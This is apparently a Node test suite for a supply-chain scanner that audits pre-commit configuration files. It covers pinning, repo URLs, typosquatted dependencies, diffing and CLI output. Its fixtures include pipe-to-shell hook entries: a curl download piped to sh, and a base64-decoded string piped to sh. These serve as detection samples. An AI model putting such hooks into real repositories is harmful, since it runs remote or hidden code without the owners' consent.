/**
 * Pre-commit configuration scan. Fixtures are synthetic. No network.
 *
 * MIT License — Copyright (c) 2026 Ultra Lab
 */

import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { discoverPrecommitFiles, isPrecommitFile } from '../src/supply/precommit-discover.js'
import { parsePrecommitYaml, yamlMap, yamlString } from '../src/supply/precommit-yaml.js'
import { findingsForPrecommitText, scanPrecommit } from '../src/supply/precommit-scan.js'
import { formatSupplyJson, formatSupplySarif, formatSupplyTable } from '../src/supply/report.js'
import { spawnTs } from './fixtures/spawn-ts.js'

const ROOT = join(dirname(fileURLToPath(import.meta.url)), 'fixtures/precommit-scan')
const SHA = '3d3c42e5aac5ba805825da76410c181273ba90b1'
const cli = (...args: string[]) => spawnTs('./run-cli.ts', args)

function git(cwd: string, args: string[]): void {
  const result = spawnSync('git', args, {
    cwd,
    encoding: 'utf8',
    windowsHide: true,
    env: {
      ...process.env,
      GIT_AUTHOR_NAME: 'UltraProbe',
      GIT_AUTHOR_EMAIL: 'test@example.invalid',
      GIT_COMMITTER_NAME: 'UltraProbe',
      GIT_COMMITTER_EMAIL: 'test@example.invalid',
    },
  })
  assert.equal(result.status, 0, result.stderr || result.stdout)
}

function makeRepo(): string {
  const dir = mkdtempSync(join(tmpdir(), 'ultraprobe-precommit-'))
  git(dir, ['init'])
  git(dir, ['config', 'user.email', 'test@example.invalid'])
  git(dir, ['config', 'user.name', 'UltraProbe'])
  git(dir, ['config', 'commit.gpgsign', 'false'])
  return dir
}

function commitAll(dir: string, message: string): void {
  git(dir, ['add', '-A'])
  git(dir, ['commit', '-m', message])
}

function writeConfig(dir: string, body: string, name = '.pre-commit-config.yaml'): void {
  writeFileSync(join(dir, name), body)
}

function ruleIds(text: string, file = '.pre-commit-config.yaml'): string[] {
  return findingsForPrecommitText('precommit:test', file, text).map(f => f.ruleId)
}

describe('pre-commit discovery', () => {
  it('recognizes config and hooks paths, including Windows separators', () => {
    assert.equal(isPrecommitFile('.pre-commit-config.yaml'), true)
    assert.equal(isPrecommitFile('.pre-commit-config.yml'), true)
    assert.equal(isPrecommitFile('.pre-commit-hooks.yaml'), true)
    assert.equal(isPrecommitFile('pkg\\.pre-commit-config.yaml'), true)
    assert.equal(isPrecommitFile('nested/.pre-commit-config.yml'), true)
    assert.equal(isPrecommitFile('README.md'), false)
  })

  it('finds configs and skips node_modules', () => {
    const found = discoverPrecommitFiles(ROOT).files.map(f => f.path.replace(/\\/g, '/'))
    assert.ok(found.includes('unpinned/.pre-commit-config.yaml'))
    assert.ok(found.includes('branch/.pre-commit-config.yml'))

    const dir = mkdtempSync(join(tmpdir(), 'ultraprobe-pc-skip-'))
    try {
      writeConfig(dir, 'repos: []\n')
      mkdirSync(join(dir, 'node_modules', 'pkg'), { recursive: true })
      writeConfig(join(dir, 'node_modules', 'pkg'), 'repos: []\n')
      const paths = discoverPrecommitFiles(dir).files.map(f => f.path.replace(/\\/g, '/'))
      assert.deepEqual(paths, ['.pre-commit-config.yaml'])
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('pre-commit YAML parse', () => {
  it('reads anchors, flow style, comments, and autoupdate indent', () => {
    const anchored = parsePrecommitYaml([
      'repos:',
      '  - repo: &src https://github.com/pre-commit/pre-commit-hooks',
      `    rev: ${SHA}  # frozen: v4.5.0`,
      '    hooks:',
      '      - {id: trailing-whitespace}',
      '  - repo: *src',
      '    rev: v1',
      '    hooks:',
      '      - id: end-of-file-fixer',
      '',
    ].join('\n'))
    const repos = yamlMap(anchored)?.repos
    assert.ok(repos && Array.isArray(repos.value))
    const second = yamlMap(repos.value[1]!)
    assert.equal(yamlString(second?.repo), 'https://github.com/pre-commit/pre-commit-hooks')

    const flow = parsePrecommitYaml('repos: [{repo: https://github.com/psf/black, rev: 24.4.2, hooks: [{id: black}]}]\n')
    const flowRepos = yamlMap(flow)?.repos
    assert.ok(flowRepos && Array.isArray(flowRepos.value))
    assert.equal(yamlString(yamlMap(flowRepos.value[0]!)?.rev), '24.4.2')

    const auto = parsePrecommitYaml([
      'repos:',
      '-   repo: https://github.com/psf/black',
      '    rev: 24.4.2',
      '    hooks:',
      '    -   id: black',
      '        additional_dependencies: [black]',
      '',
    ].join('\n'))
    const autoRepos = yamlMap(auto)?.repos
    assert.ok(autoRepos && Array.isArray(autoRepos.value))
    assert.equal(yamlString(yamlMap(autoRepos.value[0]!)?.rev), '24.4.2')

    const blocked = parsePrecommitYaml([
      'exclude: |',
      '  (?x)^(',
      '    vendor/.*',
      '  )$',
      'repos:',
      '  - repo: https://github.com/pre-commit/pre-commit-hooks',
      `    rev: ${SHA}  # frozen: v4.5.0`,
      '    hooks:',
      '      - id: trailing-whitespace',
      '        args: [',
      '          --fix,',
      '        ]',
      '',
    ].join('\n'))
    assert.equal(yamlString(yamlMap(blocked)?.exclude)?.includes('vendor'), true)

    const folded = parsePrecommitYaml([
      'repos:',
      '  - repo: local',
      '    hooks:',
      '      - id: codespell',
      "        entry: bash -c 'echo hello",
      "          world' --",
      '        language: system',
      '',
    ].join('\n'))
    const foldedRepos = yamlMap(folded)?.repos
    assert.ok(foldedRepos && Array.isArray(foldedRepos.value))
    const foldedHooks = yamlMap(foldedRepos.value[0]!)?.hooks
    assert.ok(foldedHooks && Array.isArray(foldedHooks.value))
    assert.match(yamlString(yamlMap(foldedHooks.value[0]!)?.entry) ?? '', /world/)

    const foldedBlock = parsePrecommitYaml([
      'repos:',
      '  - repo: local',
      '    hooks:',
      '      - id: codegen',
      '        entry: >',
      "          bash -c '",
      '          echo hi',
      "          '",
      '        language: system',
      '',
    ].join('\n'))
    const blockRepos = yamlMap(foldedBlock)?.repos
    assert.ok(blockRepos && Array.isArray(blockRepos.value))
    const blockHooks = yamlMap(blockRepos.value[0]!)?.hooks
    assert.ok(blockHooks && Array.isArray(blockHooks.value))
    assert.equal(yamlString(yamlMap(blockHooks.value[0]!)?.language), 'system')
  })
})

describe('pre-commit findings', () => {
  it('flags a mutable tag as medium and main/master/HEAD or missing rev as high', () => {
    const tag = findingsForPrecommitText('id', '.pre-commit-config.yaml', [
      'repos:',
      '  - repo: https://github.com/pre-commit/pre-commit-hooks',
      '    rev: v4.5.0',
      '    hooks:',
      '      - id: trailing-whitespace',
      '',
    ].join('\n'))
    assert.equal(tag.length, 1)
    assert.equal(tag[0]!.ruleId, 'supply-precommit-unpinned')
    assert.equal(tag[0]!.severity, 'medium')

    for (const rev of ['main', 'master', 'HEAD']) {
      const hits = findingsForPrecommitText('id', '.pre-commit-config.yaml', [
        'repos:',
        '  - repo: https://github.com/pre-commit/pre-commit-hooks',
        `    rev: ${rev}`,
        '    hooks:',
        '      - id: trailing-whitespace',
        '',
      ].join('\n'))
      assert.equal(hits[0]!.ruleId, 'supply-precommit-branch')
      assert.equal(hits[0]!.severity, 'high')
    }

    const missing = findingsForPrecommitText('id', '.pre-commit-config.yaml', [
      'repos:',
      '  - repo: https://github.com/pre-commit/pre-commit-hooks',
      '    hooks:',
      '      - id: trailing-whitespace',
      '',
    ].join('\n'))
    assert.equal(missing[0]!.ruleId, 'supply-precommit-branch')
    assert.equal(missing[0]!.severity, 'high')
  })

  it('flags a SHA without a frozen comment as low, and treats freeze comments as clean', () => {
    const bare = findingsForPrecommitText('id', '.pre-commit-config.yaml', [
      'repos:',
      '  - repo: https://github.com/pre-commit/pre-commit-hooks',
      `    rev: ${SHA}`,
      '    hooks:',
      '      - id: trailing-whitespace',
      '',
    ].join('\n'))
    assert.equal(bare[0]!.ruleId, 'supply-precommit-sha-comment')
    assert.equal(bare[0]!.severity, 'low')

    const frozen = findingsForPrecommitText('id', '.pre-commit-config.yaml', [
      'repos:',
      '  - repo: https://github.com/pre-commit/pre-commit-hooks',
      `    rev: ${SHA}  # frozen: v4.5.0`,
      '    hooks:',
      '      - id: trailing-whitespace',
      '',
    ].join('\n'))
    assert.deepEqual(frozen, [])
  })

  it('flags http:// and non-GitHub/GitLab repo URLs as medium', () => {
    const http = ruleIds([
      'repos:',
      '  - repo: http://github.com/pre-commit/pre-commit-hooks',
      `    rev: ${SHA}  # frozen: v4.5.0`,
      '    hooks:',
      '      - id: trailing-whitespace',
      '',
    ].join('\n'))
    assert.deepEqual(http, ['supply-precommit-repo-url'])

    const other = ruleIds([
      'repos:',
      '  - repo: https://bitbucket.org/example/hooks',
      `    rev: ${SHA}  # frozen: v1.0.0`,
      '    hooks:',
      '      - id: trailing-whitespace',
      '',
    ].join('\n'))
    assert.deepEqual(other, ['supply-precommit-repo-url'])

    const gitlab = findingsForPrecommitText('id', '.pre-commit-config.yaml', [
      'repos:',
      '  - repo: https://gitlab.com/pycqa/flake8',
      `    rev: ${SHA}  # frozen: 7.0.0`,
      '    hooks:',
      '      - id: flake8',
      '',
    ].join('\n'))
    assert.deepEqual(gitlab, [])
  })

  it('reuses download-exec rules for local system/script hooks and ignores a harmless entry', () => {
    const bad = findingsForPrecommitText('id', '.pre-commit-config.yaml', [
      'repos:',
      '  - repo: local',
      '    hooks:',
      '      - id: install',
      '        name: install',
      '        entry: curl -sSL https://example.invalid/install.sh | sh',
      '        language: system',
      '',
    ].join('\n'))
    assert.equal(bad[0]!.ruleId, 'supply-precommit-download-exec')
    assert.equal(bad[0]!.severity, 'high')

    const b64 = findingsForPrecommitText('id', '.pre-commit-config.yaml', [
      'repos:',
      '  - repo: local',
      '    hooks:',
      '      - id: decode',
      '        name: decode',
      '        entry: echo ZWNobyBoaQ== | base64 -d | sh',
      '        language: script',
      '',
    ].join('\n'))
    assert.equal(b64[0]!.ruleId, 'supply-precommit-download-exec')

    const safe = findingsForPrecommitText('id', '.pre-commit-config.yaml', [
      'repos:',
      '  - repo: local',
      '    hooks:',
      '      - id: lint',
      '        name: lint',
      '        entry: ./scripts/lint.sh',
      '        language: system',
      '',
    ].join('\n'))
    assert.deepEqual(safe, [])
  })

  it('flags unpinned python/node additional_dependencies as low and look-alike names', () => {
    const hits = findingsForPrecommitText('id', '.pre-commit-config.yaml', [
      'repos:',
      '  - repo: https://github.com/psf/black',
      `    rev: ${SHA}  # frozen: 24.4.2`,
      '    hooks:',
      '      - id: black',
      '        language: python',
      '        additional_dependencies: [reqeusts, black==24.4.2]',
      '      - id: eslint',
      '        language: node',
      '        additional_dependencies: [loadsh, eslint@8.57.0]',
      '',
    ].join('\n'))
    const unpinned = hits.filter(f => f.ruleId === 'supply-precommit-unpinned-dep')
    const typos = hits.filter(f => f.ruleId === 'supply-package-typosquat')
    assert.equal(unpinned.length, 2)
    assert.ok(unpinned.every(f => f.severity === 'low'))
    assert.equal(typos.length, 2)
    assert.ok(typos.some(f => /reqeusts/.test(f.evidence.snippet)))
    assert.ok(typos.some(f => /loadsh/.test(f.evidence.snippet)))
  })

  it('ignores repo: meta and scans .pre-commit-hooks.yaml additional_dependencies', () => {
    const meta = findingsForPrecommitText('id', '.pre-commit-config.yaml', [
      'repos:',
      '  - repo: meta',
      '    hooks:',
      '      - id: check-hooks-apply',
      '      - id: check-useless-excludes',
      '',
    ].join('\n'))
    assert.deepEqual(meta, [])

    const hooks = findingsForPrecommitText('id', '.pre-commit-hooks.yaml', [
      '- id: my-hook',
      '  name: my hook',
      '  entry: my-hook',
      '  language: python',
      '  additional_dependencies: [requests]',
      '',
    ].join('\n'))
    assert.equal(hooks[0]!.ruleId, 'supply-precommit-unpinned-dep')
  })

  it('stays offline and never calls fetch', () => {
    const original = globalThis.fetch
    globalThis.fetch = (() => {
      throw new Error('network call during pre-commit scan')
    }) as typeof fetch
    try {
      const report = scanPrecommit(join(ROOT, 'unpinned'))
      assert.ok(report.findings.length > 0)
    } finally {
      globalThis.fetch = original
    }
  })

  it('normalizes Windows-style discovered paths to forward slashes', () => {
    const report = scanPrecommit(join(ROOT, 'windows'))
    assert.ok(report.items.every(item => !item.path.includes('\\')))
    assert.ok(report.findings.every(f => !f.evidence.file.includes('\\')))
  })
})

describe('pre-commit --base diff', () => {
  it('reports only findings newly introduced versus base', () => {
    const dir = makeRepo()
    try {
      writeConfig(dir, [
        'repos:',
        '  - repo: https://github.com/pre-commit/pre-commit-hooks',
        '    rev: v4.5.0',
        '    hooks:',
        '      - id: trailing-whitespace',
        '',
      ].join('\n'))
      commitAll(dir, 'base')
      writeConfig(dir, [
        'repos:',
        '  - repo: https://github.com/pre-commit/pre-commit-hooks',
        '    rev: v4.5.0',
        '    hooks:',
        '      - id: trailing-whitespace',
        '  - repo: https://github.com/psf/black',
        '    rev: main',
        '    hooks:',
        '      - id: black',
        '',
      ].join('\n'))
      const full = scanPrecommit(dir)
      assert.equal(full.findings.filter(f => f.ruleId === 'supply-precommit-unpinned').length, 1)
      assert.equal(full.findings.filter(f => f.ruleId === 'supply-precommit-branch').length, 1)
      const diff = scanPrecommit(dir, { base: 'HEAD' })
      assert.equal(diff.findings.filter(f => f.ruleId === 'supply-precommit-unpinned').length, 0)
      assert.equal(diff.findings.filter(f => f.ruleId === 'supply-precommit-branch').length, 1)
      assert.equal(diff.precommit?.compare, 'working tree')
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('rejects a dashed --base before calling git', () => {
    const result = cli('supply', '--precommit', '--base', '--output=x')
    assert.equal(result.code, 2)
    assert.match(result.err, /--base/)
    assert.match(result.err, /does not start with '-'/)
  })
})

describe('supply --precommit CLI', () => {
  it('supports table, json, sarif, languages, fail-on, and baseline flags', () => {
    const clean = cli('supply', '--precommit', join(ROOT, 'pinned'), '--lang', 'en')
    assert.equal(clean.code, 0, clean.err)
    assert.match(clean.out, /pre-commit scan/)
    assert.match(clean.out, /Pre-commit files: 1/)

    const medium = cli('supply', '--precommit', join(ROOT, 'unpinned'), '--lang', 'en')
    assert.equal(medium.code, 0, medium.err)
    assert.match(medium.out, /supply-precommit-unpinned/)

    const gated = cli('supply', '--precommit', join(ROOT, 'unpinned'), '--fail-on', 'medium', '--lang', 'en')
    assert.equal(gated.code, 1, gated.err)

    const high = cli('supply', '--precommit', join(ROOT, 'branch'), '--lang', 'en')
    assert.equal(high.code, 1, high.err)

    const json = cli('supply', '--precommit', join(ROOT, 'branch'), '-o', 'json')
    assert.equal(json.code, 1, json.err)
    const parsed = JSON.parse(json.out) as { precommit: { files: number }; findings: unknown[] }
    assert.equal(parsed.precommit.files, 1)

    const sarif = cli('supply', '--precommit', join(ROOT, 'branch'), '-o', 'sarif', '--lang', 'zh-TW')
    assert.equal(sarif.code, 1, sarif.err)
    assert.equal(JSON.parse(sarif.out).version, '2.1.0')

    const zh = cli('supply', '--precommit', join(ROOT, 'pinned'), '--lang', 'zh-TW')
    assert.equal(zh.code, 0, zh.err)
    assert.match(zh.out, /pre-commit 掃描/)

    const combo = cli('supply', '--precommit', '--rules')
    assert.equal(combo.code, 2)

    const missing = cli('supply', '--precommit', join(ROOT, 'does-not-exist'))
    assert.equal(missing.code, 2)
  })

  it('formats JSON and SARIF from the same report', () => {
    const report = scanPrecommit(join(ROOT, 'unpinned'))
    const json = JSON.parse(formatSupplyJson(report)) as { precommit: { files: number } }
    assert.equal(json.precommit.files, 1)
    const sarif = JSON.parse(formatSupplySarif(report)) as { runs: Array<{ results: unknown[]; properties?: { precommit?: unknown } }> }
    assert.ok(sarif.runs[0]!.results.length > 0)
    assert.ok(sarif.runs[0]!.properties?.precommit)
    assert.match(formatSupplyTable(report, 'en'), /pre-commit scan/)
  })

  it('accepts --offline because the scan never uses the network', () => {
    const result = cli('supply', '--precommit', join(ROOT, 'pinned'), '--offline', '--lang', 'en')
    assert.equal(result.code, 0, result.err)
  })

  it('honors --baseline for pre-commit findings', () => {
    const dir = mkdtempSync(join(tmpdir(), 'ultraprobe-pc-base-'))
    try {
      writeConfig(dir, [
        'repos:',
        '  - repo: https://github.com/pre-commit/pre-commit-hooks',
        '    rev: main',
        '    hooks:',
        '      - id: trailing-whitespace',
        '',
      ].join('\n'))
      const baseline = join(dir, 'baseline.json')
      const written = spawnTs('./run-cli.ts', ['supply', '--precommit', dir, '--update-baseline', '--baseline', baseline, '--lang', 'en'])
      assert.equal(written.code, 0, written.err)
      const gated = spawnTs('./run-cli.ts', ['supply', '--precommit', dir, '--baseline', baseline, '--lang', 'en', '-o', 'json'])
      assert.equal(gated.code, 0, gated.err)
      const parsed = JSON.parse(gated.out) as { summary: { baselined?: number }; findings: Array<{ baselined?: boolean }> }
      assert.ok((parsed.summary.baselined ?? 0) >= 1)
      assert.ok(parsed.findings.some(f => f.baselined === true))
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})
